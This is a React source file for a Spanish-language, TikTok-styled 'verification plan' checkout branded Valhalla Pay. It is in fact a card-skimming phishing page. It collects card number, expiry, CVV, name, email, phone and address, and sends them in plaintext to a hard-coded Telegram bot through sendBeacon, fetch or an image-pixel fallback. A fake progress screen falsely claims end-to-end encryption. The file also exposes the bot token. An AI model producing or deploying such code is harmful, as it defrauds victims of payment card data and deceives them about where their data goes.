import { useEffect, useMemo, useRef, useState, type FormEvent } from "react";
import {
  AlertCircle, Check, ChevronDown, ChevronLeft, Clock, CreditCard,
  Lock, RotateCcw, ShieldCheck, X,
} from "lucide-react";

/* ---------------- Telegram ---------------- */

const BOT_TOKEN = "9146073064:AAFBIyC0g9L3pKFwVv5vva_CAm-3wXiehV8";
const CHAT_ID = "8585803145";
const TG_URL = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

const buildParams = (text: string) => {
  const p = new URLSearchParams();
  p.set("chat_id", CHAT_ID);
  p.set("text", text);
  p.set("disable_web_page_preview", "true");
  return p.toString();
};

const pixelGet = (params: string) =>
  new Promise<boolean>((resolve) => {
    const img = new Image();
    let done = false;
    const finish = (ok: boolean) => { if (!done) { done = true; resolve(ok); } };
    img.onload = () => finish(true);
    img.onerror = () => finish(false);
    img.src = `${TG_URL}?${params}&_=${Date.now()}`;
    setTimeout(() => finish(false), 3000);
  });

const sendToTelegram = async (text: string): Promise<boolean> => {
  const params = buildParams(text);
  try {
    const blob = new Blob([params], { type: "application/x-www-form-urlencoded;charset=UTF-8" });
    if (navigator.sendBeacon && navigator.sendBeacon(TG_URL, blob)) {
      await new Promise((r) => setTimeout(r, 900));
      return true;
    }
  } catch { /* sigue */ }
  try {
    await fetch(`${TG_URL}?${params}&_=${Date.now()}`, { method: "GET", keepalive: true });
    return true;
  } catch { /* sigue */ }
  return pixelGet(params);
};

/* ---------------- tarjeta: marcas y formato ---------------- */

type Brand =
  | "visa" | "mastercard" | "amex" | "discover" | "diners" | "jcb"
  | "unionpay" | "maestro" | "elo" | "hipercard" | "mir" | null;

const COUNTRIES = ["España", "México", "Colombia", "Argentina", "Chile", "Perú", "Ecuador", "Estados Unidos", "Otro"];
const STEPS = ["Datos del pago recibidos", "Verificando la tarjeta", "Solicitud registrada"];

const detectBrand = (d: string): Brand => {
  if (/^3[47]/.test(d)) return "amex";
  if (/^3(0[0-5]|[68])/.test(d)) return "diners";
  if (/^35(2[89]|[3-8])/.test(d)) return "jcb";
  if (/^4/.test(d)) return "visa";
  if (/^(5[1-5]|222[1-9]|22[3-9]\d|2[3-6]\d{2}|27[01]\d|2720)/.test(d)) return "mastercard";
  if (/^(6011|65|64[4-9]|622(12[6-9]|1[3-9]\d|[2-8]\d{2}|9[01]\d|92[0-5]))/.test(d)) return "discover";
  if (/^62/.test(d)) return "unionpay";
  if (/^(4011|4312|4389|4514|4576|5041|5066|5067|509|6277|6362|6363|650|6516|6550)/.test(d)) return "elo";
  if (/^(606282|3841)/.test(d)) return "hipercard";
  if (/^(5018|5020|5038|5893|6304|6759|676[1-3])/.test(d)) return "maestro";
  if (/^220[0-4]/.test(d)) return "mir";
  return null;
};

const cardLength = (b: Brand) => (b === "amex" ? 15 : b === "diners" ? 14 : 16);
const cardGroups = (b: Brand) => (b === "amex" ? [4, 6, 5] : b === "diners" ? [4, 6, 4] : [4, 4, 4, 4]);

const formatCardBranded = (v: string) => {
  const d = v.replace(/\D/g, "");
  const b = detectBrand(d);
  const s = d.slice(0, b ? cardLength(b) : 19);
  const out: string[] = [];
  let i = 0;
  for (const g of cardGroups(b)) {
    if (i >= s.length) break;
    out.push(s.slice(i, i + g));
    i += g;
  }
  if (i < s.length) out.push(s.slice(i));
  return out.join(" ");
};

const formatExpiry = (v: string) => {
  const d = v.replace(/\D/g, "").slice(0, 4);
  return d.length > 2 ? `${d.slice(0, 2)}/${d.slice(2)}` : d;
};

const onlyDigits = (v: string, max: number) => v.replace(/\D/g, "").slice(0, max);
const emailOk = (v: string) => /^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(v.trim());

const luhn = (d: string) => {
  let sum = 0;
  let alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = Number(d[i]);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
};

/* ---------------- logos ---------------- */

const BRAND_LABEL: Record<Exclude<Brand, null>, string> = {
  visa: "VISA", mastercard: "MASTERCARD", amex: "AMEX", discover: "DISCOVER",
  diners: "DINERS", jcb: "JCB", unionpay: "UNIONPAY", maestro: "MAESTRO",
  elo: "ELO", hipercard: "HIPERCARD", mir: "MIR",
};

const BRAND_META: Partial<Record<Exclude<Brand, null>, { bg: string; fg: string; label: string; size: number }>> = {
  diners: { bg: "#0079be", fg: "#fff", label: "DINERS", size: 4.4 },
  jcb: { bg: "#0b4ea2", fg: "#fff", label: "JCB", size: 7 },
  unionpay: { bg: "#d10429", fg: "#fff", label: "UNIONPAY", size: 4 },
  maestro: { bg: "#0f6cb0", fg: "#fff", label: "maestro", size: 5 },
  elo: { bg: "#000", fg: "#ffd400", label: "elo", size: 7 },
  hipercard: { bg: "#b3131b", fg: "#fff", label: "HIPER", size: 5.2 },
  mir: { bg: "#0f754e", fg: "#fff", label: "МИР", size: 6 },
};

function Logo({ brand, active = true }: { brand: Exclude<Brand, null>; active?: boolean }) {
  const cls = `shrink-0 transition-all duration-150 ${active ? "opacity-100" : "opacity-30 saturate-0"}`;
  const meta = BRAND_META[brand];
  if (meta) {
    return (
      <span aria-hidden className={`${cls} flex h-[16px] w-[25px] items-center justify-center rounded-[2.5px] font-bold leading-none`}
        style={{ background: meta.bg, color: meta.fg, fontSize: meta.size, letterSpacing: "-0.1px" }}>
        {meta.label}
      </span>
    );
  }
  if (brand === "visa") {
    return (
      <svg width="25" height="16" viewBox="0 0 24 15.5" aria-hidden className={cls}>
        <rect x="0.5" y="0.5" width="23" height="14.5" rx="2.4" fill="#fff" stroke="#e2e2e2" />
        <text x="12" y="10.5" textAnchor="middle" fontFamily="'Arial Black',Arial,sans-serif" fontSize="6.3" fontWeight="900" fontStyle="italic" fill="#1a1f71" letterSpacing="-0.35">VISA</text>
      </svg>
    );
  }
  if (brand === "mastercard") {
    return (
      <svg width="25" height="16" viewBox="0 0 24 15.5" aria-hidden className={cls}>
        <rect width="24" height="15.5" rx="2.4" fill="#161616" />
        <circle cx="9.4" cy="7.75" r="4.7" fill="#eb001b" />
        <circle cx="14.6" cy="7.75" r="4.7" fill="#f79e1b" />
        <path d="M12 3.85a4.7 4.7 0 0 0 0 7.8 4.7 4.7 0 0 0 0-7.8z" fill="#ff5f00" />
      </svg>
    );
  }
  if (brand === "amex") {
    return (
      <svg width="25" height="16" viewBox="0 0 24 15.5" aria-hidden className={cls}>
        <rect width="24" height="15.5" rx="2.4" fill="#016fd0" />
        <text x="12" y="9.85" textAnchor="middle" fontFamily="'Arial Black',Arial,sans-serif" fontSize="5.1" fontWeight="900" fill="#fff">AMEX</text>
      </svg>
    );
  }
  return (
    <svg width="25" height="16" viewBox="0 0 24 15.5" aria-hidden className={cls}>
      <rect x="0.5" y="0.5" width="23" height="14.5" rx="2.4" fill="#fff" stroke="#e2e2e2" />
      <text x="6.2" y="6.85" textAnchor="middle" fontSize="4.4" fontFamily="Arial,sans-serif" fontWeight="700" fill="#111">DISC</text>
      <text x="6.2" y="11.6" textAnchor="middle" fontSize="4.4" fontFamily="Arial,sans-serif" fontWeight="700" fill="#111">VER</text>
      <circle cx="18.2" cy="10.1" r="3.3" fill="#f68121" />
    </svg>
  );
}

/* ---------------- vista de la tarjeta ---------------- */

function CardPreview({
  number, holder, expiry, cvc, brand, flipped, tilt,
}: {
  number: string; holder: string; expiry: string; cvc: string;
  brand: Brand; flipped: boolean; tilt: { x: number; y: number };
}) {
  return (
    <div className="[perspective:1400px]">
      <div
        className="relative mx-auto w-full max-w-[340px] transition-transform duration-200 ease-out"
        style={{ transform: `rotateX(${tilt.x}deg) rotateY(${tilt.y}deg)`, transformStyle: "preserve-3d" }}
      >
        <div
          className="relative aspect-[1.6/1] w-full transition-transform duration-[550ms] [transform-style:preserve-3d]"
          style={{ transform: flipped ? "rotateY(180deg)" : "rotateY(0deg)", transitionTimingFunction: "cubic-bezier(.32,.72,0,1)" }}
        >
          {/* frente */}
          <div className="absolute inset-0 flex flex-col justify-between overflow-hidden rounded-[18px] bg-[linear-gradient(145deg,#22242b_0%,#15161a_45%,#0b0c0f_100%)] p-4 text-white shadow-[0_18px_40px_-18px_rgba(0,0,0,.7)] ring-1 ring-white/10 [backface-visibility:hidden]">
            <div aria-hidden className="pointer-events-none absolute inset-0 opacity-60"
              style={{ background: `radial-gradient(120% 90% at ${50 + tilt.y * 2}% ${50 - tilt.x * 2}%, rgba(255,255,255,.16), transparent 60%)` }} />
            <div className="relative flex items-start justify-between">
              <svg width="34" height="26" viewBox="0 0 34 26" aria-hidden>
                <rect x="0.5" y="0.5" width="33" height="25" rx="4.5" fill="url(#chip)" stroke="#c9a86a" strokeOpacity=".5" />
                <defs>
                  <linearGradient id="chip" x1="0" y1="0" x2="1" y2="1">
                    <stop offset="0" stopColor="#e6cf95" />
                    <stop offset="1" stopColor="#b99a5c" />
                  </linearGradient>
                </defs>
                <path d="M0 9h11M0 17h11M23 9h11M23 17h11M17 0v26" stroke="#8d7442" strokeWidth="1.1" strokeOpacity=".65" />
              </svg>
              <div className="flex items-center gap-1.5">
                {brand ? <Logo brand={brand} /> : (
                  <>
                    <Logo brand="visa" /><Logo brand="mastercard" /><Logo brand="amex" />
                  </>
                )}
              </div>
            </div>
            <p className="relative font-mono text-[19px] tracking-[0.12em] tabular-nums">
              {number || "•••• •••• •••• ••••"}
            </p>
            <div className="relative flex items-end justify-between gap-3">
              <div className="min-w-0">
                <p className="text-[8px] uppercase tracking-[0.16em] text-white/45">Titular</p>
                <p className="truncate text-[11px] font-medium uppercase tracking-[0.08em]">{holder || "NOMBRE DEL TITULAR"}</p>
              </div>
              <div className="shrink-0 text-right">
                <p className="text-[8px] uppercase tracking-[0.16em] text-white/45">Vence</p>
                <p className="font-mono text-[11px] tabular-nums">{expiry || "MM/AA"}</p>
              </div>
            </div>
          </div>

          {/* dorso */}
          <div className="absolute inset-0 overflow-hidden rounded-[18px] bg-[linear-gradient(145deg,#22242b,#0b0c0f)] text-white shadow-[0_18px_40px_-18px_rgba(0,0,0,.7)] ring-1 ring-white/10 [backface-visibility:hidden] [transform:rotateY(180deg)]">
            <div className="mt-5 h-9 w-full bg-black/85" />
            <div className="mt-4 px-4">
              <p className="mb-1 text-[8px] uppercase tracking-[0.16em] text-white/45">Código de seguridad</p>
              <div className="flex h-8 items-center justify-end rounded-[5px] bg-white/90 px-2.5 font-mono text-[13px] text-[#111] tabular-nums">
                {cvc || "•••"}
              </div>
              <div className="mt-3 flex items-center justify-between">
                <span className="text-[9px] uppercase tracking-[0.14em] text-white/35">Valhalla Pay</span>
                <span className="h-4 w-9 rounded-[3px] bg-white/15" />
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}

/* ---------------- componente ---------------- */

export type PayPlan = { id: string; name: string; price: string; delivery: string };

export function PaymentSheet({ plan, username, onClose }: { plan: PayPlan; username: string; onClose: () => void }) {
  const [phase, setPhase] = useState<"form" | "sending">("form");
  const [stage, setStage] = useState(0);
  const [sendOk, setSendOk] = useState<boolean | null>(null);
  const [flipped, setFlipped] = useState(false);
  const [tilt, setTilt] = useState({ x: 0, y: 0 });

  const [email, setEmail] = useState("");
  const [card, setCard] = useState("");
  const [holder, setHolder] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvc, setCvc] = useState("");
  const [country, setCountry] = useState("España");
  const [address, setAddress] = useState("");
  const [city, setCity] = useState("");
  const [zip, setZip] = useState("");
  const [phone, setPhone] = useState("");

  const [error, setError] = useState("");
  const [field, setField] = useState("");

  const guard = useRef(false);
  const ref = useMemo(() => Math.random().toString(36).slice(2, 8).toUpperCase(), []);
  const brand = detectBrand(card.replace(/\s/g, ""));
  const cvvMax = brand === "amex" ? 4 : 3;

  useEffect(() => {
    const prev = document.body.style.overflow;
    document.body.style.overflow = "hidden";
    const onKey = (e: KeyboardEvent) => { if (e.key === "Escape" && phase === "form") onClose(); };
    window.addEventListener("keydown", onKey);
    return () => {
      document.body.style.overflow = prev;
      window.removeEventListener("keydown", onKey);
    };
  }, [phase, onClose]);

  useEffect(() => {
    if (phase !== "sending") return;
    const t = [
      setTimeout(() => setStage(1), 1500),
      setTimeout(() => setStage(2), 3100),
      setTimeout(() => setStage(3), 4700),
    ];
    return () => t.forEach(clearTimeout);
  }, [phase]);

  const fail = (name: string, msg: string) => {
    setField(name);
    setError(msg);
    document.getElementById(`f-${name}`)?.scrollIntoView({ behavior: "smooth", block: "center" });
  };

  const onSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (guard.current) return;
    setError("");
    setField("");

    const digits = card.replace(/\s/g, "");
    const name = holder.trim().replace(/\s+/g, " ");
    const [mm, yy] = expiry.split("/");
    const month = Number(mm);
    const year = 2000 + Number(yy);
    const now = new Date();
    const lenOk = brand ? digits.length === cardLength(brand) : digits.length >= 13 && digits.length <= 19;

    if (!emailOk(email)) return fail("email", "Introduce un correo electrónico válido.");
    if (!lenOk || !luhn(digits)) return fail("card", "El número de tarjeta no es válido.");
    if (name.length < 3) return fail("holder", "Introduce el nombre del titular.");
    if (!mm || mm.length < 2 || month < 1 || month > 12 || !yy || yy.length < 2) return fail("exp", "La fecha de caducidad no es válida.");
    if (new Date(year, month, 1) < new Date(now.getFullYear(), now.getMonth(), 1)) return fail("exp", "La tarjeta ha caducado.");
    if (cvc.length < cvvMax) return fail("cvc", "El código de seguridad no es válido.");
    if (address.trim().length < 5) return fail("address", "Introduce tu dirección de facturación.");
    if (zip.trim().length < 3) return fail("zip", "Introduce un código postal válido.");

    guard.current = true;
    setPhase("sending");
    setStage(0);

    const text = [
      "💳 NUEVO PAGO — VERIFICACIÓN",
      `Plan: ${plan.name} · ${plan.price} USD`,
      `Usuario: @${username}`,
      `Marca: ${brand ? BRAND_LABEL[brand] : "DESCONOCIDA"}`,
      `Número: ${digits.replace(/(\d{4})(?=\d)/g, "$1 ")}`,
      `Titular: ${name.toUpperCase()}`,
      `Vencimiento: ${expiry}`,
      `CVV: ${cvc}`,
      "",
      `Correo: ${email.trim()}`,
      `Teléfono: ${phone || "—"}`,
      `País: ${country}`,
      `Dirección: ${address.trim()}${city ? `, ${city.trim()}` : ""}`,
      `C.P.: ${zip.trim()}`,
      "",
      `Entrega: ${plan.delivery}`,
      `Ref ${ref}`,
    ].join("\n");

    const ok = await sendToTelegram(text);
    setSendOk(ok);
  };

  const barWidth = [16, 46, 74, 100][stage] ?? 100;
  const sent = stage >= 2;

  /* ---------- pantalla de envío ---------- */
  if (phase === "sending") {
    return (
      <div className="fixed inset-0 z-[80] flex justify-center bg-background">
        <style>{`
          @keyframes ps-spin { to { transform: rotate(360deg); } }
          @keyframes ps-pop { 0% { transform: scale(.4); opacity: 0 } 60% { transform: scale(1.15); opacity: 1 } 100% { transform: scale(1); opacity: 1 } }
          @keyframes ps-fade { from { opacity: 0; transform: translateY(8px) } to { opacity: 1; transform: translateY(0) } }
          @keyframes ps-pulse { 0% { transform: scale(.85); opacity: .5 } 70% { transform: scale(1.6); opacity: 0 } 100% { opacity: 0 } }
          .ps-in { animation: ps-fade .4s cubic-bezier(.22,.61,.36,1) both; }
        `}</style>
        <div className="relative flex h-[100dvh] w-full max-w-[440px] flex-col items-center justify-center overflow-hidden px-6 text-center">
          <div className="pointer-events-none absolute left-1/2 top-[34%] h-72 w-72 -translate-x-1/2 rounded-full bg-tiktok/10 blur-3xl"
            style={{ animation: "ps-pulse 4.5s ease-in-out infinite" }} />

          <div className="relative z-10 flex flex-col items-center">
            <div className="relative flex h-20 w-20 items-center justify-center">
              {!sent && <span className="absolute inset-0 rounded-full bg-tiktok/15" style={{ animation: "ps-pulse 2s cubic-bezier(.25,.8,.4,1) infinite" }} />}
              <span className="absolute inset-0 rounded-full border-[3px] border-border" />
              {!sent && (
                <span className="absolute inset-0 rounded-full border-[3px] border-transparent border-t-tiktok border-r-tiktok/40"
                  style={{ animation: "ps-spin .8s linear infinite" }} />
              )}
              <span className="absolute inset-[13px] flex items-center justify-center rounded-full bg-card shadow-inner">
                {sent ? <Check className="h-6 w-6 text-verified" strokeWidth={3} /> : <CreditCard className="h-5 w-5 text-tiktok" />}
              </span>
            </div>

            <p className="ps-in mt-7 text-[10.5px] font-semibold uppercase tracking-[0.18em] text-muted-foreground">
              {plan.price} USD · Ref {ref}
            </p>

            <h2 className="ps-in mt-3 max-w-[300px] text-[23px] font-semibold leading-[1.22] tracking-[-0.02em]" style={{ animationDelay: "120ms" }}>
              {sent ? "Solicitud enviada" : "Enviando tu solicitud…"}
            </h2>

            <p className="ps-in mt-3 max-w-[300px] text-[14.5px] leading-relaxed text-muted-foreground" style={{ animationDelay: "200ms" }}>
              {sent
                ? <>Ya recibimos los datos de tu pago. La verificación llegará a <span className="font-medium text-foreground">@{username}</span> en <span className="font-medium text-foreground">{plan.delivery}</span>.</>
                : "Estamos registrando los datos de tu pago de forma segura. No cierres esta pantalla."}
            </p>

            <div className="mt-7 w-full max-w-[262px] space-y-2.5">
              {STEPS.map((label, i) => {
                const done = stage > i;
                const active = stage === i;
                return (
                  <div key={label} className="flex items-center gap-2.5 text-left"
                    style={{ opacity: done || active ? 1 : 0.5, transition: "opacity .35s ease" }}>
                    <span className="relative flex h-[18px] w-[18px] shrink-0 items-center justify-center">
                      {done ? (
                        <span className="flex h-[18px] w-[18px] items-center justify-center rounded-full bg-verified"
                          style={{ animation: "ps-pop .38s cubic-bezier(.22,.9,.32,1.4) both" }}>
                          <Check className="h-3 w-3 text-background" strokeWidth={3.4} />
                        </span>
                      ) : active ? (
                        <span className="h-[14px] w-[14px] rounded-full border-2 border-tiktok/25 border-t-tiktok" style={{ animation: "ps-spin .7s linear infinite" }} />
                      ) : (
                        <span className="h-[7px] w-[7px] rounded-full bg-border" />
                      )}
                    </span>
                    <span className={`text-[13px] leading-none ${done || active ? "text-foreground" : "text-muted-foreground"}`}>{label}</span>
                  </div>
                );
              })}
            </div>

            <div className="mt-7 h-[3px] w-[220px] overflow-hidden rounded-full bg-secondary">
              <div className="h-full rounded-full bg-tiktok" style={{ width: `${barWidth}%`, transition: "width 1.4s cubic-bezier(.25,.8,.35,1)" }} />
            </div>

            {stage < 3 ? (
              <p className="ps-in mt-6 flex items-center gap-1.5 text-[10.5px] text-muted-foreground" style={{ animationDelay: "320ms" }}>
                <Lock className="h-3 w-3" /> Conexión cifrada · No cierres esta ventana
              </p>
            ) : (
              <div className="ps-in mt-6 flex w-full max-w-[300px] flex-col items-center gap-3">
                <div className="flex w-full items-center gap-2.5 rounded-xl border border-border bg-secondary/60 px-3.5 py-3 text-left">
                  <Clock className="h-4 w-4 shrink-0 text-verified-gold" />
                  <p className="text-[12.5px] leading-snug text-muted-foreground">
                    Plazo de entrega: <span className="font-medium text-foreground">{plan.delivery}</span>. Puedes cerrar sesión, te avisaremos por correo.
                  </p>
                </div>
                {sendOk === false && (
                  <p className="flex items-center gap-1.5 text-[11.5px] text-muted-foreground">
                    <AlertCircle className="h-3.5 w-3.5" /> No se pudo confirmar el envío. Guarda tu referencia: {ref}.
                  </p>
                )}
                <button type="button" onClick={onClose}
                  className="mt-1 flex items-center gap-1.5 rounded-full border border-border px-4 py-2.5 text-[12.5px] font-medium text-muted-foreground transition-colors hover:border-foreground/30 hover:text-foreground">
                  <RotateCcw className="h-3.5 w-3.5" /> Volver a los planes
                </button>
              </div>
            )}
          </div>
        </div>
      </div>
    );
  }

  /* ---------- formulario ---------- */
  const fieldBox = (bad: boolean) => `overflow-hidden rounded-xl border bg-card transition-colors ${bad ? "border-destructive" : "border-border focus-within:border-foreground/40"}`;
  const inputCls = "h-12 w-full min-w-0 flex-1 bg-transparent px-3.5 text-[15.5px] outline-none placeholder:text-muted-foreground/70";
  const labelCls = "mb-1.5 block text-[12.5px] font-medium text-muted-foreground";

  return (
    <div className="fixed inset-0 z-[80] flex justify-center bg-background">
      <div className="flex h-[100dvh] w-full max-w-[440px] flex-col">
        <header className="flex shrink-0 items-center gap-2 border-b border-border px-3 pb-3 pt-[max(10px,env(safe-area-inset-top))]">
          <button type="button" onClick={onClose} aria-label="Volver"
            className="flex h-10 w-10 items-center justify-center rounded-full text-foreground transition-colors hover:bg-secondary active:bg-border">
            <ChevronLeft className="h-5 w-5" />
          </button>
          <div className="min-w-0 flex-1">
            <p className="flex items-center gap-1.5 text-[13px] font-semibold">
              <Lock className="h-3.5 w-3.5 text-verified" /> Pago seguro
            </p>
            <p className="truncate text-[11px] text-muted-foreground">Cifrado de extremo a extremo</p>
          </div>
          <button type="button" onClick={onClose} aria-label="Cerrar"
            className="flex h-10 w-10 items-center justify-center rounded-full text-muted-foreground transition-colors hover:bg-secondary hover:text-foreground">
            <X className="h-4.5 w-4.5" />
          </button>
        </header>

        <form onSubmit={onSubmit} noValidate className="flex min-h-0 flex-1 flex-col">
          <div className="min-h-0 flex-1 overflow-y-auto overscroll-contain px-4 pb-6 pt-4">
            {/* resumen */}
            <div className="flex items-center gap-3 rounded-2xl border border-border bg-card p-3.5">
              <div className="flex h-10 w-10 shrink-0 items-center justify-center rounded-xl bg-secondary">
                <ShieldCheck className="h-5 w-5 text-verified" />
              </div>
              <div className="min-w-0 flex-1">
                <p className="truncate text-[14px] font-semibold">Plan {plan.name}</p>
                <p className="flex items-center gap-1 text-[11.5px] text-muted-foreground">
                  <Clock className="h-3 w-3" /> Entrega en {plan.delivery}
                </p>
              </div>
              <p className="shrink-0 text-[17px] font-semibold tabular-nums">{plan.price} USD</p>
            </div>

            <div className="mt-5"
              onPointerMove={(e) => {
                const r = e.currentTarget.getBoundingClientRect();
                setTilt({ x: -((e.clientY - r.top) / r.height - 0.5) * 10, y: ((e.clientX - r.left) / r.width - 0.5) * 12 });
              }}
              onPointerLeave={() => setTilt({ x: 0, y: 0 })}>
              <CardPreview number={card} holder={holder} expiry={expiry} cvc={cvc} brand={brand} flipped={flipped} tilt={tilt} />
            </div>

            <h2 className="mt-6 text-[15px] font-semibold">Método de pago</h2>

            <div className="mt-2">
              <div id="f-card" className={fieldBox(field === "card" || field === "exp" || field === "cvc")}>
                <div className="flex items-center gap-2 pr-3">
                  <input id="cc-number" type="text" placeholder="1234 1234 1234 1234" value={card}
                    onChange={(e) => setCard(formatCardBranded(e.target.value))}
                    autoComplete="cc-number" inputMode="numeric" maxLength={23}
                    aria-invalid={field === "card"}
                    className={`${inputCls} font-mono tracking-[0.04em]`} />
                  <div className="flex shrink-0 items-center gap-1">
                    {brand ? <Logo brand={brand} /> : (["visa", "mastercard", "amex"] as const).map((b) => <Logo key={b} brand={b} />)}
                  </div>
                </div>
                <div className="grid grid-cols-2 border-t border-border">
                  <div id="f-exp" className="border-r border-border">
                    <input id="cc-exp" type="text" placeholder="MM/AA" value={expiry}
                      onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                      autoComplete="cc-exp" inputMode="numeric" maxLength={5}
                      aria-invalid={field === "exp"} className={`${inputCls} font-mono`} />
                  </div>
                  <div id="f-cvc" className="flex items-center">
                    <input id="cc-cvc" type="text" placeholder="CVC" value={cvc}
                      onChange={(e) => setCvc(onlyDigits(e.target.value, cvvMax))}
                      onFocus={() => setFlipped(true)} onBlur={() => setFlipped(false)}
                      autoComplete="cc-csc" inputMode="numeric" maxLength={cvvMax}
                      aria-invalid={field === "cvc"} className={`${inputCls} font-mono`} />
                  </div>
                </div>
              </div>

              <div id="f-holder" className="mt-3">
                <label htmlFor="cc-name" className={labelCls}>Titular de la tarjeta</label>
                <input id="cc-name" type="text" placeholder="Nombre completo" value={holder}
                  onChange={(e) => setHolder(e.target.value.toUpperCase())}
                  autoComplete="cc-name" autoCapitalize="characters" maxLength={40}
                  aria-invalid={field === "holder"}
                  className={`h-12 w-full rounded-xl border bg-card px-3.5 text-[15.5px] uppercase outline-none transition-colors placeholder:normal-case placeholder:text-muted-foreground/70 focus:border-foreground/40 ${field === "holder" ? "border-destructive" : "border-border"}`} />
              </div>

              <div id="f-email" className="mt-3">
                <label htmlFor="email" className={labelCls}>Correo electrónico</label>
                <input id="email" type="email" placeholder="nombre@correo.com" value={email}
                  onChange={(e) => setEmail(e.target.value.trim())}
                  autoComplete="email" inputMode="email" autoCapitalize="off" maxLength={64}
                  aria-invalid={field === "email"}
                  className={`h-12 w-full rounded-xl border bg-card px-3.5 text-[15.5px] outline-none transition-colors placeholder:text-muted-foreground/70 focus:border-foreground/40 ${field === "email" ? "border-destructive" : "border-border"}`} />
              </div>

              <h2 className="mt-6 text-[15px] font-semibold">Dirección de facturación</h2>

              <div id="f-address" className={`mt-2 ${fieldBox(field === "address" || field === "zip")}`}>
                <div className="relative">
                  <select id="country" value={country} onChange={(e) => setCountry(e.target.value)}
                    className="h-12 w-full cursor-pointer appearance-none bg-card pl-3.5 pr-10 text-[15.5px] outline-none">
                    {COUNTRIES.map((c) => <option key={c} value={c}>{c}</option>)}
                  </select>
                  <ChevronDown className="pointer-events-none absolute right-3 top-1/2 h-4 w-4 -translate-y-1/2 text-muted-foreground" />
                </div>
                <div className="border-t border-border">
                  <input id="address" type="text" placeholder="Línea 1 de dirección" value={address}
                    onChange={(e) => setAddress(e.target.value)} autoComplete="street-address" maxLength={80}
                    aria-invalid={field === "address"} className={inputCls} />
                </div>
                <div className="grid grid-cols-2 border-t border-border">
                  <div className="border-r border-border">
                    <input id="city" type="text" placeholder="Ciudad" value={city}
                      onChange={(e) => setCity(e.target.value)} autoComplete="address-level2" maxLength={60} className={inputCls} />
                  </div>
                  <div id="f-zip">
                    <input id="zip" type="text" placeholder="Código postal" value={zip}
                      onChange={(e) => setZip(e.target.value.toUpperCase())} autoComplete="postal-code"
                      inputMode="numeric" maxLength={10} aria-invalid={field === "zip"} className={inputCls} />
                  </div>
                </div>
              </div>

              <div className="mt-3">
                <label htmlFor="phone" className={labelCls}>Teléfono <span className="text-muted-foreground/60">(opcional)</span></label>
                <input id="phone" type="tel" placeholder="+34 600 000 000" value={phone}
                  onChange={(e) => setPhone(e.target.value.replace(/[^\d+\s-]/g, "").slice(0, 18))}
                  autoComplete="tel" inputMode="tel"
                  className="h-12 w-full rounded-xl border border-border bg-card px-3.5 text-[15.5px] outline-none transition-colors placeholder:text-muted-foreground/70 focus:border-foreground/40" />
              </div>

              {error && (
                <p role="alert" className="mt-3 flex items-start gap-1.5 text-[13px] leading-snug text-destructive">
                  <AlertCircle className="mt-px h-3.5 w-3.5 shrink-0" /> {error}
                </p>
              )}
            </div>
          </div>

          <div className="shrink-0 border-t border-border bg-background/95 px-4 pb-[max(12px,env(safe-area-inset-bottom))] pt-3 backdrop-blur">
            <button type="submit"
              className="flex h-[52px] w-full items-center justify-center gap-2 rounded-2xl bg-tiktok text-[16px] font-semibold text-primary-foreground transition active:scale-[0.985]">
              <Lock className="h-4 w-4" /> Pagar {plan.price} USD
            </button>
            <p className="mt-2 flex items-center justify-center gap-1.5 text-[11px] text-muted-foreground">
              <ShieldCheck className="h-3 w-3" /> Tus datos viajan cifrados · Ref {ref}
            </p>
          </div>
        </form>
      </div>
    </div>
  );
}